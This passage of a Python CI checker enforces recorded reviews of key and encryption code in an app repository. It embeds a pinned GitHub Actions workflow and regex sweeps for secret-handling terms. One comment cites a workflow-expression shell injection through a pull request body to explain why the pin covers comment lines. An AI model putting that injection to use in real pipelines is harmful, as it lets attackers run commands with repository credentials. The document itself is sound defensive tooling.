#!/usr/bin/env python3
"""Fail a PR into native-ui or main that changes key or encryption code without a recorded review.

The review itself (the key-crypto-reviewer agent, docs/REVIEW.md section 4)
happens outside CI. When the reviewer approves a commit, the author adds a
trailer line to a commit made after the review (an empty commit is fine):

    Key-Review: <full 40-hex sha of the reviewed commit>

The rule has no order and no "newest": there must be ONE reviewed commit at
which every key-path file the PR changed matches the PR head (same blob, or
absent for a deletion). Files that each match a different reviewed commit are
not a state anyone reviewed together. The files
come from `git diff --no-renames <merge-base> <head>` filtered by
scripts/key-paths.txt. A reviewed commit is a trailer sha that is a commit of
`<base>..<head>` (reachable from head, not from base): a trailer naming an
older commit cannot approve a deletion or a rollback, and another PR's trailer
that arrived through a merge of the base does not count. A rebase changes
every sha, so after a rebase the old trailers name commits that are no longer
in the range: add a new trailer naming the rebased commit.

GitHub merges the head into the CURRENT base. A key file that changed on the
base side too since the merge base would merge into content nobody reviewed,
(and the base's version is not the PR's) so the check fails it: merge the base into the branch, get the merged content
reviewed, and the merge base moves and the case clears.

The cutover PR itself (head ref native-ui, from this repository, into main) is exempt: docs/REVIEW.md
section 7's security review covers that range.

This cannot prove a review happened. It catches a forgotten one and a stale
one: an edit after the review.

Usage:
  scripts/check-key-review.py [--base origin/native-ui] [--head HEAD] [--repo DIR]
                              [--base-ref main --head-ref native-ui --head-repo O/R --this-repo O/R]
  scripts/check-key-review.py --queue --base <queue base_sha> --head <queue head_sha>
  scripts/check-key-review.py --lint        # key-paths.txt vs docs/REVIEW.md, the sweep, the key-review.yml pin
                                            # and key calls outside the key list (no per-line exemption)
  scripts/check-key-review.py --self-test   # the checker's own logic
Exit 0 = pass, 1 = fail, 2 = could not run (bad ref, no history).
"""
import argparse
import contextlib
import difflib
import io
import fnmatch
import os
import re
import subprocess
import sys
import tempfile

HERE = os.path.dirname(os.path.abspath(__file__))
KEY_PATHS_FILE = os.path.join(HERE, "key-paths.txt")
SHA_RE = re.compile(r"^[0-9a-f]{40}$")


class Fatal(Exception):
    pass


# A git hook (pre-push runs host-check) exports GIT_DIR, GIT_INDEX_FILE and
# friends; left in place they point `git -C <scratch repo>` at the real
# repository. Every call names its repository explicitly, so drop them.
_GIT_ENV = {k: v for k, v in os.environ.items()
            if not (k.startswith("GIT_") and k not in ("GIT_SSH", "GIT_SSH_COMMAND", "GIT_ASKPASS"))}
# The PR's objects are untrusted: a refs/replace ref must not rewrite the history the check reads.
_GIT_ENV["GIT_NO_REPLACE_OBJECTS"] = "1"


# The self-test's scratch repositories must not read the developer's git
# config (signing, hooks, templates, aliases): while it runs, every git call
# gets an empty global and system config and no hooks.
_SCRATCH = [False]


def git(repo, *args, check=True):
    env, pre = _GIT_ENV, []
    if _SCRATCH[0]:
        env = dict(_GIT_ENV, GIT_CONFIG_GLOBAL=os.devnull, GIT_CONFIG_NOSYSTEM="1")
        pre = ["-c", "core.hooksPath="]
    p = subprocess.run(["git", "-C", repo, *pre, *args], capture_output=True, env=env)
    # Paths in a PR can be any bytes: decode losslessly (a bad name then fails closed, never crashes).
    p.stdout = p.stdout.decode("utf-8", errors="surrogateescape")
    p.stderr = p.stderr.decode("utf-8", errors="surrogateescape")
    if check and p.returncode != 0:
        raise Fatal("git %s failed: %s" % (" ".join(args), p.stderr.strip()))
    return p


def load_patterns(path=KEY_PATHS_FILE):
    pats = []
    with open(path) as f:
        for line in f:
            line = line.strip()
            if line and not line.startswith("#"):
                pats.append(line)
    if not pats:
        raise Fatal("%s lists no paths" % path)
    return pats


def is_key_path(path, patterns):
    """Case-insensitive (macOS and Windows checkouts are), and a `dir/` pattern also matches the bare
    path `dir`, which is what a directory replaced by a symlink or a submodule looks like."""
    path = path.casefold()
    for pat in patterns:
        pat = pat.casefold()
        if pat.endswith("/"):
            if path.startswith(pat) or path == pat[:-1]:
                return True
        elif path == pat or fnmatch.fnmatchcase(path, pat):
            return True
    return False


def blob(repo, ref, path):
    """`<mode> <object id>` of `path` at `ref`, or None when it is absent. The mode is part of the answer:
    a file that becomes a symlink or gains the executable bit keeps its blob id."""
    # Any git error (a corrupt or missing object, a bad ref) is fatal: None is only for "ls-tree worked
    # and the path is not there", never for "git could not tell".
    p = git(repo, "ls-tree", "-z", ref, "--", path)
    for ent in p.stdout.split("\0"):
        meta, _, name = ent.partition("\t")
        if name == path:
            mode, _typ, oid = meta.split()
            return "%s %s" % (mode, oid)
    return None


def reviewed_commits(repo, base, head):
    """(shas of base..head that a Key-Review trailer names, ignored trailer values)."""
    in_range = set(git(repo, "rev-list", "%s..%s" % (base, head)).stdout.split())
    out = git(repo, "log", "--format=%x01%(trailers:key=Key-Review,valueonly)", "%s..%s" % (base, head)).stdout
    good, ignored = [], []
    for rec in out.split("\x01"):
        for v in (x.strip() for x in rec.splitlines()):
            if not v:
                continue
            if SHA_RE.match(v.lower()):
                p = git(repo, "rev-parse", "--verify", "-q", v.lower() + "^{commit}", check=False)
                if p.returncode == 0 and p.stdout.strip() in in_range:
                    good.append(p.stdout.strip())
                    continue
            ignored.append(v)
    return good, ignored


def is_cutover(base_ref, head_ref, head_repo="", this_repo=""):
    """The one PR the gate does not apply to: native-ui into main (REVIEW.md section 7).
    A fork can have a branch called native-ui, so the head must live in this repository."""
    return base_ref == "main" and head_ref == "native-ui" and bool(this_repo) and head_repo == this_repo


def doc_paths(review_text):
    """The paths section 4 of REVIEW.md lists: backticked tokens holding a `/` (or ending in .entitlements)."""
    a = review_text.index("## 4. Key and encryption code")
    a = review_text.index("The paths:", a)
    z = review_text.index("\n\n`scripts/key-paths.txt` is the machine-readable form", a)
    return set(t for t in re.findall(r"`([^`\s]+)`", review_text[a:z]) if "/" in t or t.endswith(".entitlements"))


def docs_agree(review_text, patterns):
    """(in the list but not the doc, in the doc but not the list)."""
    d = doc_paths(review_text)
    return sorted(set(patterns) - d), sorted(d - set(patterns))


def check(repo, base, head, patterns, say=print, base_name=None):
    """Returns True when the change passes."""
    for ref in (base, head):
        if git(repo, "rev-parse", "--verify", "-q", ref + "^{commit}", check=False).returncode != 0:
            raise Fatal("cannot resolve %r (is history fetched? try fetch-depth: 0)" % ref)
    mb_p = git(repo, "merge-base", base, head, check=False)
    if mb_p.returncode != 0:
        raise Fatal("no merge base between %s and %s (shallow checkout?)" % (base, head))
    mb = mb_p.stdout.strip()
    changed = [f for f in git(repo, "diff", "--name-only", "--no-renames", "-z", mb, head).stdout.split("\0") if f]
    key_changed = sorted(f for f in changed if is_key_path(f, patterns))
    if not key_changed:
        say("no key or encryption path changed")
        return True
    say("key or encryption paths changed (%d):" % len(key_changed))
    for f in key_changed:
        say("  " + f)

    # Both sides changed the file (and the base's version is not the PR's): GitHub's merge result is unreviewed.
    both = [f for f in key_changed
            if blob(repo, base, f) != blob(repo, mb, f) and blob(repo, base, f) != blob(repo, head, f)]
    if both:
        name = base_name or base.split("/", 1)[-1]
        for f in both:
            say("FAIL: %s changed %s too; merge %s into the branch and get a review of the result." % (name, f, name))
        return False

    reviewed, ignored = reviewed_commits(repo, base, head)
    for v in ignored:
        say("ignored Key-Review trailer %r: not the full 40-hex sha of a commit of this change (%s..%s)" % (v, base, head))
    if not reviewed:
        say("FAIL: no usable 'Key-Review: <sha>' trailer in the commits of this change.")
        say("Run the key-crypto-reviewer on the change, then add that trailer in a later commit, naming the reviewed commit.")
        return False
    say("reviewed commits: " + ", ".join(sorted(set(r[:12] for r in reviewed))))

    # ONE reviewed commit must match the head for every changed key file (same blob, or absent for a
    # deletion): files that each match some other reviewed commit are not a state anyone reviewed together.
    def misses(r):
        # The files the head changed AND the files the reviewed commit changed: a file that r changed and
        # that was later reverted to the base's content is no longer what was reviewed.
        r_mb = git(repo, "merge-base", base, r).stdout.strip()  # a git error is fatal (exit 2)
        r_changed = [f for f in git(repo, "diff", "--name-only", "--no-renames", "-z", r_mb, r).stdout.split("\0")
                     if f and is_key_path(f, patterns)]
        return sorted(f for f in set(key_changed) | set(r_changed) if blob(repo, head, f) != blob(repo, r, f))
    best = min(sorted(set(reviewed)), key=lambda r: len(misses(r)))
    stale = misses(best)
    if stale:
        say("FAIL: a review of the current content is needed: no single reviewed commit matches every changed key file.")
        say("Closest is %s; these files differ from it:" % best[:12])
        for f in stale:
            say("  " + f)
        return False
    say("key review recorded: every changed key path matches the reviewed commit %s" % best[:12])
    return True


def check_queue(repo, base, head, patterns, say=print, base_name=None):
    """The merge queue's view: `base`..`head` is a chain of merge commits, one per queued PR, each
    merging the PR's tip into the state before it. The full check runs per PR, with that state as the
    base and the PR's tip as the head, so a key file the base changed since the PR's own check fails
    here, where the PR check could not see it. Needs the MERGE method: anything else raises Fatal."""
    for ref in (base, head):
        if git(repo, "rev-parse", "--verify", "-q", ref + "^{commit}", check=False).returncode != 0:
            raise Fatal("cannot resolve %r (is history fetched? try fetch-depth: 0)" % ref)
    chain = git(repo, "rev-list", "--first-parent", "--reverse", "%s..%s" % (base, head)).stdout.split()
    if not chain:
        raise Fatal("%s..%s is empty: nothing is queued" % (base, head))
    base_sha = git(repo, "rev-parse", base + "^{commit}").stdout.strip()
    first = git(repo, "rev-list", "--parents", "-n", "1", chain[0]).stdout.split()[1:2]
    if first != [base_sha]:
        say("FAIL: the first queued commit %s does not have --base %s as its first parent: the queue branch does not start at the base." % (chain[0][:12], base_sha[:12]))
        return False
    ok = True
    for c in chain:
        parents = git(repo, "rev-list", "--parents", "-n", "1", c).stdout.split()[1:]
        if len(parents) != 2:
            say("FAIL: queue commit %s has %d parent(s), not a merge of one PR into the base: the key-review gate needs the MERGE method." % (c[:12], len(parents)))
            ok = False
            continue
        p0, p1 = parents
        say("queued PR tip %s into %s:" % (p1[:12], p0[:12]))
        if not check_merge_result(repo, c, p0, p1, patterns, say):
            ok = False
        if not check(repo, p0, p1, patterns, say=say, base_name=base_name):
            ok = False
    return ok


def check_merge_result(repo, c, p0, p1, patterns, say):
    """The merge commit c of PR tip p1 into p0 must not carry a key-path change the PR did not make and
    the PR check did not see: a rename on the base that moved the PR's edit into a key path, or an
    edit made inside the merge commit itself. Every key path c changes against p0 must be one the PR
    changed, with exactly the PR's content."""
    mb = git(repo, "merge-base", p0, p1, check=False).stdout.strip()
    if not mb:
        say("FAIL: no merge base between %s and %s" % (p0[:12], p1[:12]))
        return False
    def keyset(a, b):
        out = git(repo, "diff", "--name-only", "--no-renames", "-z", a, b).stdout.split("\0")
        return set(f for f in out if f and is_key_path(f, patterns))
    pr_changed = keyset(mb, p1)
    bad = sorted(f for f in keyset(p0, c) if f not in pr_changed or blob(repo, c, f) != blob(repo, p1, f))
    if bad:
        say("FAIL: the merge changes key paths the PR itself did not (a rename or an edit in the merge commit):")
        for f in bad:
            say("  " + f)
        return False
    return True


# .github/workflows/key-review.yml, pinned WHOLE: every byte, comments and blank lines included.
# No line is free: GitHub expands ${{ }} inside run: scripts before bash runs, comment lines too
# (`# ${{ github.event.pull_request.body }}` injects shell), and a comment line can end a block scalar
# or follow the checker's trailing backslash. Every edit to the workflow, a comment included, updates
# this text in the same PR (both files are key paths).
WORKFLOW_CANON = r"""
# The key and encryption review gate (docs/REVIEW.md section 4): ONE workflow, ONE job, ONE check
# context, "Key review recorded", for pull requests and for the merge queue.
#
# Why a workflow of its own on `pull_request_target`: GitHub runs that event's workflow FILE from the
# DEFAULT branch (main), never the PR's or the base's, and each step below fetches the BASE branch's
# tip and runs the checker and scripts/key-paths.txt from there (git show into $tmp), never the PR's.
# So a PR into native-ui cannot delete or weaken the gate by editing ci.yml, the checker or
# scripts/key-paths.txt. main's copy of this file is the trust root for the PR leg, and before the
# cutover nothing lints it: PRs into main take the no-checker exit. Until then main's copy is
# guarded only by main's own ruleset (every merge into main is the maintainer's), and the cutover
# diff check (docs/REVIEW.md section 7) compares the copies.
# A PR that edits THIS file changes nothing for itself; the PR leg uses the new version only once it
# is on main, the merge-queue leg once it merges. In the merge queue (`merge_group`) the
# workflow comes from the queue commit, which holds the PR's version of this file: .github/workflows/
# is a key path, so the PR gate already required a key review for any edit.
#
# Every event runs the checker. No step in this job may succeed without it, except "the base has no
# checker" (the `# no-checker` lines).
#
# PINNED: scripts/check-key-review.py --lint requires this WHOLE file, comments, blank lines and this
# header included, to equal WORKFLOW_CANON in the checker byte for byte. No line is free: GitHub
# expands ${{ }} expressions inside run: scripts before bash runs, comment lines too, and a comment
# line can end a block scalar or follow a trailing backslash. So every edit to this file, a comment
# included, must update WORKFLOW_CANON in the same PR, and both are key paths. The pin does not judge
# the edit; the key review does. main's copy (which runs the PR
# leg) and native-ui's must stay identical; --lint sees only this checkout's copy, so the cutover
# checks it: git diff origin/main origin/native-ui -- .github/workflows/key-review.yml prints nothing.
#
# Security, because `pull_request_target` has a base-repository token:
#   - permissions: contents: read, no secret is used, checkout does not persist credentials;
#   - NO PR CODE RUNS. The default or base branch is checked out, never the PR; its commits are only fetched as git objects.
#     The checker (from the base) runs git plumbing on them: rev-parse, merge-base, diff --name-only
#     --no-renames, ls-tree, rev-list, log with a trailers format. It never checks the PR tree out,
#     executes, imports or builds anything from it. Git config comes from the clone (a fetch
#     brings objects, not config) and refs/replace is ignored (GIT_NO_REPLACE_OBJECTS). The PR's own
#     self-test and lint run in ci.yml, in a different checkout.
#
# Bootstrap: the PR leg runs only once this file is on main, the merge-queue leg once it is on the
# queue's target branch. main carries this file before the cutover so PRs into native-ui are gated;
# main has no checker or key-paths.txt until the cutover (docs/REVIEW.md section 7), so a PR or queue
# run into main exits through the "no checker" branch until then, and is gated from the cutover on.
name: Key review

on:
  pull_request_target:
    types: [opened, synchronize, reopened, edited]
    branches: [native-ui, main]
  merge_group:
    branches: [native-ui, main]

permissions:
  contents: read

concurrency:
  group: key-review-${{ github.event.pull_request.number || github.event.merge_group.head_sha }}
  cancel-in-progress: true

jobs:
  key-review:
    name: Key review recorded
    runs-on: ubuntu-latest
    timeout-minutes: 10
    env:
      # The PR's objects are untrusted: ignore refs/replace.
      GIT_NO_REPLACE_OBJECTS: "1"
    steps:
      # actions/checkout v4.2.2, pinned by sha. pull_request_target checks out the default or base
      # branch's tip (never the PR); merge_group checks out the queue's head commit. Full history, all
      # branches. Only git plumbing runs on this clone; the checker itself comes from the base tip.
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683
        with:
          fetch-depth: 0
          persist-credentials: false

      - name: Pull request
        if: ${{ github.event_name == 'pull_request_target' }}
        env:
          GH_TOKEN: ${{ github.token }}
          PR: ${{ github.event.pull_request.number }}
          HEAD_SHA: ${{ github.event.pull_request.head.sha }}
          EVENT_BASE_SHA: ${{ github.event.pull_request.base.sha }}
          BASE_REF: ${{ github.event.pull_request.base.ref }}
          HEAD_REF: ${{ github.event.pull_request.head.ref }}
          HEAD_REPO: ${{ github.event.pull_request.head.repo.full_name }}
          THIS_REPO: ${{ github.repository }}
        run: |
          set -euo pipefail
          auth="AUTHORIZATION: basic $(printf 'x-access-token:%s' "$GH_TOKEN" | base64 | tr -d '\n')"
          # The BASE branch's tip at run time, not the possibly stale sha the event carries.
          git -c "http.https://github.com/.extraheader=$auth" fetch --no-tags --no-recurse-submodules --quiet origin "+refs/heads/${BASE_REF}:refs/remotes/origin/${BASE_REF}"
          base_tip="$(git rev-parse "refs/remotes/origin/${BASE_REF}")"
          echo "base $BASE_REF: tip now $base_tip, event carried $EVENT_BASE_SHA"
          # No checker on the base means no gate. Any other git failure fails the run.
          for f in scripts/check-key-review.py scripts/key-paths.txt; do
            if ! git cat-file -e "$base_tip:$f" 2>/dev/null; then
              listing="$(git ls-tree --name-only "$base_tip" -- "$f")"
              if [ -z "$listing" ]; then
                echo "key-review gate NOT applied: $BASE_REF has no $f"
                exit 0 # no-checker
              fi
              echo "cannot read $f at $base_tip"; exit 1
            fi
          done
          tmp="$(mktemp -d)"
          git show "$base_tip:scripts/check-key-review.py" > "$tmp/check-key-review.py"
          git show "$base_tip:scripts/key-paths.txt" > "$tmp/key-paths.txt"
          # Objects only: fetch the PR's commits, never check them out.
          git -c "http.https://github.com/.extraheader=$auth" fetch --no-tags --no-recurse-submodules --quiet origin "+refs/pull/${PR}/head:refs/remotes/pr/head"
          [ "$(git rev-parse refs/remotes/pr/head)" = "$HEAD_SHA" ] || { echo "the PR head moved since this run was queued; a newer run follows"; exit 1; }
          echo "key-review gate: PR head $HEAD_SHA"
          # The checker needs no token.
          unset GH_TOKEN
          python3 -I "$tmp/check-key-review.py" --repo "$PWD" --base "$base_tip" --head "$HEAD_SHA" \
            --base-ref "$BASE_REF" --head-ref "$HEAD_REF" --head-repo "$HEAD_REPO" --this-repo "$THIS_REPO"

      - name: Merge queue
        if: ${{ github.event_name == 'merge_group' }}
        env:
          GH_TOKEN: ${{ github.token }}
          BASE_SHA: ${{ github.event.merge_group.base_sha }}
          HEAD_SHA: ${{ github.event.merge_group.head_sha }}
          BASE_REF: ${{ github.event.merge_group.base_ref }}
        run: |
          set -euo pipefail
          branch="${BASE_REF#refs/heads/}"
          auth="AUTHORIZATION: basic $(printf 'x-access-token:%s' "$GH_TOKEN" | base64 | tr -d '\n')"
          # The checker and the path list come from the target branch's tip at run time, the same
          # source as the pull-request step. The walk still starts at base_sha, which is the tip or
          # the head of the previous queued group.
          git -c "http.https://github.com/.extraheader=$auth" fetch --no-tags --no-recurse-submodules --quiet origin "+refs/heads/${branch}:refs/remotes/origin/${branch}"
          base_tip="$(git rev-parse "refs/remotes/origin/${branch}")"
          echo "base $branch: tip now $base_tip, queue walks from $BASE_SHA"
          for f in scripts/check-key-review.py scripts/key-paths.txt; do
            if ! git cat-file -e "$base_tip:$f" 2>/dev/null; then
              listing="$(git ls-tree --name-only "$base_tip" -- "$f")"
              if [ -z "$listing" ]; then
                echo "key-review gate NOT applied: $branch has no $f"
                exit 0 # no-checker
              fi
              echo "cannot read $f at $base_tip"; exit 1
            fi
          done
          tmp="$(mktemp -d)"
          git show "$base_tip:scripts/check-key-review.py" > "$tmp/check-key-review.py"
          git show "$base_tip:scripts/key-paths.txt" > "$tmp/key-paths.txt"
          # The checker needs no token.
          unset GH_TOKEN
          python3 -I "$tmp/check-key-review.py" --repo "$PWD" --queue --base "$BASE_SHA" --head "$HEAD_SHA" \
            --base-ref "${BASE_REF#refs/heads/}"
"""[1:]


def _shown(line):
    """A workflow line for the diff, with any byte outside printable ASCII shown as \\xNN."""
    return "".join(chr(b) if 0x20 <= b <= 0x7e else "\\x%02x" % b for b in line)


def lint_workflow(raw):
    """Problems in .github/workflows/key-review.yml (bytes): it must equal WORKFLOW_CANON byte for byte."""
    if isinstance(raw, str):
        raw = raw.encode("utf-8")
    want = WORKFLOW_CANON.encode("ascii")
    if raw == want:
        return []
    diff = list(difflib.unified_diff([_shown(l) for l in want.split(b"\n")], [_shown(l) for l in raw.split(b"\n")],
                                     "pinned (WORKFLOW_CANON)", "key-review.yml", lineterm=""))
    return ["key-review.yml differs from WORKFLOW_CANON in scripts/check-key-review.py; every edit to the "
            "workflow, a comment or blank line included, must update the pin in the same PR:\n"
            + ("\n".join(diff) or "(the bytes differ but no line does)")]


# ---------------------------------------------------------------- sweep

NOT_LISTED_FILE = os.path.join("scripts", "key-paths-not-listed.txt")
SWEEP_EXTS = (".rs", ".kt", ".java", ".swift", ".slint", ".entitlements")
SWEEP_NAMES = ("AndroidManifest.xml",)
# Generated binding code, named exactly so a new generated file shows up instead of hiding in a directory.
GENERATED = (
    "android/native/app/src/main/java/uniffi/graffito_ffi/graffito_ffi.kt",
    "android/native/app/src/main/java/uniffi/graffito_shell/graffito_shell.kt",
    "apple/GraffitoKit/Sources/graffito_ffi.swift",
    "apple/GraffitoKit/Sources/graffito_shell.swift",
)
SWEEP_TERMS = re.compile("|".join([
    # capture protection and field hygiene
    r"secureWindow|securePolicy|FLAG_SECURE|privacySensitive|set_window_secure|set_secure_screen|excludeFromAutofill",
    r"NSWindowSharingNone|isSecureTextEntry|SecureField",
    # keychain and Keystore APIs
    r"SecItem|KeyStore|Cipher|kSecAttr|setUserAuthenticationRequired|keychain::|store_secret|load_secret|delete_secret",
    # key and seed vocabulary
    r"derive_spending_key|tweaked_seckey|secret_key|SecretKey|seckey|[Mm]nemonic|[Ss]eed|xprv|Xpriv|\b[Ww]if\b|_[Ww]if\b",
    r"[a-z][Ww]if[A-Z_]|[Pp]assphrase|[Pp]assword|[Mm]l_?[Kk]em|MLKEM|ML-KEM|[Pp]rivate.?[Kk]ey",
    # encryption
    r"[Ee]ncrypt|[Dd]ecrypt|(?<![A-Za-z-])[Nn]once|HKDF|Argon|ChaCha|\bAES",
    # randomness
    r"[Ee]ntropy|[Dd]ice|getrandom|OsRng|thread_rng|SecureRandom|SecRandom",
    # secret handling
    r"\bSecret\b|zeroize|Zeroiz|[Cc]lipboard",
    # a native front end unwrapping a shell secret (`RedactedSecret.reveal()` and its kin)
    r"\.reveal\(",
    # which certificates a TLS client trusts (a node login goes over it)
    r"RootCertStore|webpki_roots|ClientConfig|ServerCertVerifier|danger_accept|\.dangerous\(|platform_verifier",
    # the cloud backup of the key
    r"[Bb]lock.?[Ss]tore|[Bb]ackup.?[Rr]ecord",
    # access and storage
    r"[Bb]iometric|LAContext|[Pp]resence|NSFileProtection|[Dd]ata.?[Pp]rotection",
    r"allowBackup|dataExtractionRules|fullBackupContent|keychain-access-groups|isExcludedFromBackup",
    # screenshots and QR scanning (a private key QR goes through the camera)
    r"[Bb]lock.?[Ss]creenshots|AVCaptureSession|AVCaptureMetadataOutput|ProcessCameraProvider|ImageAnalysis|BarcodeScanner",
    # manifests and entitlements
    r"uses-permission|ubiquity-kvstore|com\.apple\.developer|com\.apple\.security",
    # signing
    r"sighash|PSBT|[Pp]sbt|(?<![A-Za-z])sign_",
    # what makes or sends a transaction of a notebook with the parts that sign it
    r"notebook_send::",
    # the saved contacts of the notebooks: for which card a private note is sealed
    r"\bContactsKey\b",
    # the opened keys of a notebook, named by the code that holds or passes them
    r"\bNotebookKeys\b",
    # the same vocabulary in any case, and the words the terms above miss (bare keychain or keystore,
    # seed or recovery phrase, ECDH, KDFs, curve and HD-key crates)
    r"(?i:xprv|xpriv|tprv|\bwif\b|seed.?phrase|recovery.?phrase|passphrase|(?<![a-z])argon2?|ml.?kem|mlkem|kyber|ecdh|x25519"
    r"|sighash|entropy|keystore|keychain|shared.?secret|hmac|pbkdf|hkdf|scrypt|secp256k1|schnorr|keypair|bip32|bip39"
    r"|bip85|mnemonic)",
]))


_PLACEHOLDER = re.compile(r"^(?:todo|tbd|fixme|xxx+|wip|n/?a|none|null|nil|reason|placeholder|exempt(?:ed)?|ok|okay|same|"
                          r"same as above|see above|ditto|not a key path|not key|no key|skip|ignore|later|-+|\.+|\?+)$")


def real_reason(reason):
    """A reason says what the hit is and why the file is not a key path: at least four words and 16
    letters, not a placeholder word, and not starting with TODO, TBD, FIXME or XXX."""
    r = reason.strip()
    norm = re.sub(r"[\s.,;:!]+$", "", r.lower())
    if _PLACEHOLDER.match(norm) or re.match(r"^(?:todo|tbd|fixme|xxx)\b", norm):
        return False
    return len(r.split()) >= 4 and len(re.findall(r"[A-Za-z]", r)) >= 16


def load_not_listed(path):
    """[(pattern, reason)]: one `path reason` per line; a missing reason is an error."""
    out = []
    with open(path) as f:
        for n, line in enumerate(f, 1):
            line = line.strip()
            if not line or line.startswith("#"):
                continue
            parts = line.split(None, 1)
            if len(parts) < 2:
                raise Fatal("%s line %d: %s has no reason" % (path, n, parts[0]))
            if not real_reason(parts[1]):
                raise Fatal("%s line %d: %s needs a real reason (what the hit is and why the file is not a key path), not %r"
                            % (path, n, parts[0], parts[1]))
            out.append((parts[0], parts[1]))
    return out


def _pat_match(path, pat):
    return path == pat or (pat.endswith("/") and path.startswith(pat)) or fnmatch.fnmatchcase(path, pat)


def sweep(root, say=print, generated=GENERATED):
    """Every tracked source file that uses a key, encryption, randomness, secret-handling, storage or
    signing term must be listed in key-paths.txt or exempted, with a reason, in key-paths-not-listed.txt.
    0 clean, 1 problems, 2 nothing to sweep."""
    pats = load_patterns(os.path.join(root, "scripts", "key-paths.txt"))
    exempt = load_not_listed(os.path.join(root, NOT_LISTED_FILE))
    out = git(root, "ls-files", "-z", check=False)
    if out.returncode != 0:
        raise Fatal("git ls-files failed: %s" % out.stderr.strip())
    files = [f for f in out.stdout.split("\0") if f and f not in generated
             and (f.endswith(SWEEP_EXTS) or os.path.basename(f) in SWEEP_NAMES)]
    if not files:
        say("key-path-sweep: no source files to sweep")
        return 2
    hits, unreadable = [], []
    for f in files:
        try:
            with open(os.path.join(root, f), encoding="utf-8", errors="replace") as fh:
                if SWEEP_TERMS.search(fh.read()):
                    hits.append(f)
        except OSError as e:
            unreadable.append((f, e.strerror or type(e).__name__))
    hitset = set(hits)
    bad = 0
    for f, why in unreadable:
        # A tracked file the sweep cannot read is not a clean file: it might hold a key term.
        say("tracked file cannot be read (%s), so it was not swept: %s" % (why, f))
        bad += 1
    for h in hits:
        if not is_key_path(h, pats) and not any(_pat_match(h, e[0]) for e in exempt):
            say("unlisted key-term hit: " + h)
            bad += 1
    for e, _ in exempt:
        if not any(_pat_match(h, e) for h in hits):
            say("not-listed entry matches no hit (stale): " + e)
            bad += 1
        elif "*" not in e and not e.endswith("/") and is_key_path(e, pats):
            say("not-listed entry also matches a listed file: " + e)
            bad += 1
    for p in pats:
        covered = [f for f in files if is_key_path(f, [p])]
        if covered and not any(f in hitset for f in covered):
            say("listed but uses no key term (list it only if it matters, or extend the terms): " + p)
            bad += 1
    n_listed = sum(1 for h in hits if is_key_path(h, pats))
    n_exempt = sum(1 for h in hits if not is_key_path(h, pats) and any(_pat_match(h, e[0]) for e in exempt))
    say("key-path-sweep: %d hit files, %d listed, %d exempted with a reason, %d problems"
        % (len(hits), n_listed, n_exempt, bad))
    return 1 if bad else 0


# The calls that store, load or reveal a secret, sign with the tweaked key, stage a recovery phrase,
# generate one or derive the spending key. A non-test production source file that uses one must be on
# the key list; there is no per-line exemption: list the file or move the call into a listed one.
KEY_CALL_TERMS = re.compile(r"keychain::(?:store|load|reveal|delete)_secret|store_secret|tweaked_seckey"
                            r"|pending_mnemonic\s*=(?![=>])|generate_mnemonic|derive_spending_key")
KEY_CALL_EXTS = (".rs", ".kt", ".java", ".swift", ".slint")
_TEST_DIRS = {"tests", "test", "androidTest", "examples", "benches", "uitests", "GraffitoTests", "GraffitoUITests"}


def is_test_source(path):
    """A test, example or UI-test file: under a test or example directory, or named *_tests / *_test
    (Rust) or *Test / *Tests (Kotlin, Java, Swift)."""
    parts = path.split("/")
    if any(p in _TEST_DIRS for p in parts[:-1]):
        return True
    stem = parts[-1].rsplit(".", 1)[0]
    return stem in ("tests", "test") or stem.endswith(("_tests", "_test", "Test", "Tests"))


# The fields of `KeyState`; the self-test compares them with the struct in KEY_STATE_FILE.
KEY_STATE_FILE = "graffito-shell/src/app/key_state.rs"
KEY_STATE_FIELDS = ("material", "pending_mnemonic", "pending_import", "pq_imported", "pq_passphrase_generated",
                    "dice_rolls", "reveal_formats", "core_rpc_session_creds", "core_rpc_login_dropped",
                    "pq_look", "pending_unlock", "reveal_asked", "person_ask", "person_pass", "import_asked", "cloud", "nbk")

# Functions and types, by whole name, that return, take, stage or activate key material, a recovery phrase or dice
# entropy and that a crate must keep public. A list kept by hand: nothing finds a missing name. The lint fails when
# an unlisted, non-test Rust file spells one outside a line that starts with `//`; a function reached under another
# name (an alias or wrapper made in a listed file) is not seen. The self-test appends each to the real driver.
# Names too common to ban alone (`seed`, `decode`, `generate`) are matched with their context in KEY_CALL_TERMS_RS.
# The shell's own functions with no caller outside `crate::app` are `pub(in crate::app)` instead.
KEY_NAMES_RS = (
    # graffito-shell: called by the root crate or by view/import_key.rs
    "activate_restored", "apply_restore_result", "apply_unlock_result", "set_reveal_word_list",
    "import_suggestion_words", "key_scan_mnemonic",
    # app_core::identity
    "KeyMaterial", "mnemonic_phrase", "dice_entropy", "mnemonic_from_dice", "mnemonic_from_dice_mixed",
    "dice_has_pattern", "realize", "realize_change",
    "canonical_key_text",
    # graffito_platform::keychain, the cloud backup: what takes or gives the key text, clears the copy, asks for the
    # person, deletes a dead key or holds the ids (its fields are in KEY_CALL_TERMS_RS)
    "cloud_backup_write", "cloud_backup_read_verified", "read_verified", "key_record", "key_text", "backup_id",
    "cloud_backup_clear", "presence_gate", "remove_invalidated_key", "BackupFields",
    # app_core::notebook_keys
    "NotebookKeys", "CardsToMake",
    # app_core::phrase_check
    "phrase_concern",
    # app_core::derive
    "leaf_from_master", "leaf_from_master_chain", "leaf_from_account", "leaf_from_account_chain",
    "leaf_from_mnemonic", "leaf_from_mnemonic_chain", "identity_from_leaf", "master_from_mnemonic", "mlkem_child_key",
    # app_core::keyexport, pqkeys, pgp_import, seedqr, compose
    "keyexport", "export_formats", "ExportFormats", "export_private_armor", "import_to_native_private",
    "generate_native_private", "parse_mlkem_key", "decode_standard", "decode_compact", "encode_standard",
    "encode_compact", "fresh_content_key",
    # notes_core
    "derive_identity_key", "derive_encryption_key", "derive_seed_entropy", "leaf_hex", "leaf_wif", "account_xprv",
    "generate_mlkem_seed", "from_seed", "export_private", "import_private", "mlkem_seed_from_child_key",
    "mlkem_keypair_from_child_key", "mlkem_keypair_from_master", "pw_key", "ecdh_shared_x", "dm_key", "from_app_seed",
    "from_bip86", "entropy_to_indices", "entropy_to_mnemonic", "mnemonic_to_seed", "Xprv", "to_xprv", "derive_hardened",
    "derive_path", "seed_mnemonic", "seed_master", "derive_leaf", "derive_spending_leaf", "taproot_tweak_seckey",
    "MlKemSecret",
    # app_core::notebook_store::Contacts and graffito-shell's nbk_people.rs: a card is accepted, or called
    # compared or an own one, nothing more is sealed for it, and the file of the contacts is written
    # (`Contacts::accept` is matched with its context in KEY_CALL_TERMS_RS)
